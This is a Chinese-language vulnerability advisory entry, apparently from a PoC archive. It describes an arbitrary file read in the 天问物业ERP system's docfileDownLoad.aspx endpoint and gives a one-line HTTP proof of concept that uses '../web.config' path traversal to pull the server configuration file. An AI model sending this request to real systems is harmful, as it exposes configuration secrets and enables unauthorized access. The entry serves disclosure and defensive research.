---
title: 天问物业ERP系统 /HM/M_Main/Personnel/docfileDownLoad.aspx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 天问
product: 天问物业ERP系统
published: '2026-04-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/v2Ge9RzKmheVx5yL66t9yTdZftR_NAfWZ_r9HP_WfsYsz-FJI1m70hp7587ltZyjG26eaP1B8oQrE5EzHj4Bs5DdhCMOSa9S1qdOF_7RQLR3ufk--gJhWpftKx9kiYLS5Tni_DEstL_FJjl_mg
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FdocfileDownLoad.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3019195.html
- https://blog.csdn.net/qq_33331244/article/details/140660578
- https://www.ddpoc.com/DVB-2024-6361.html
- https://github.com/H1d3r/vulnpocs/blob/main/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FdocfileDownLoad.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://rivers.chaitin.cn/blog/cqj60n90lnedo7thpt5g
---

# 天问物业ERP系统 /HM/M_Main/Personnel/docfileDownLoad.aspx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v2Ge9RzKmheVx5yL66t9yTdZftR_NAfWZ_r9HP_WfsYsz-FJI1m70hp7587ltZyjG26eaP1B8oQrE5EzHj4Bs5DdhCMOSa9S1qdOF_7RQLR3ufk--gJhWpftKx9kiYLS5Tni_DEstL_FJjl_mg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：天问物业ERP系统
- **收录日期**：2026-04-24
- **PoC 状态**：Public

## 描述

天问物业管理系统是一款面向物业管理企业的综合管理平台，提供房产管理、客户管理、收费管理、设备管理、合同管理等核心功能模块，广泛应用于住宅小区、商业综合体、写字楼等各类物业管理场景。天问物业 /HM/M_Main/Personnel/docfileDownLoad.aspx 接口存在文件读取漏洞，攻击者可读取服务器任意文件。

## PoC

```http
GET /HM/M_Main/Personnel/docfileDownLoad.aspx?AdjunctFile=../web.config HTTP/1.1
```

独立文件：[`pocs/2026/2026_天问物业erp系统-hm-m-main-personnel-docfiledownload-aspx-文件读取漏洞.http`](../../pocs/2026/2026_天问物业erp系统-hm-m-main-personnel-docfiledownload-aspx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FdocfileDownLoad.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3019195.html
- https://blog.csdn.net/qq_33331244/article/details/140660578
- https://www.ddpoc.com/DVB-2024-6361.html
- https://github.com/H1d3r/vulnpocs/blob/main/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FdocfileDownLoad.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://rivers.chaitin.cn/blog/cqj60n90lnedo7thpt5g
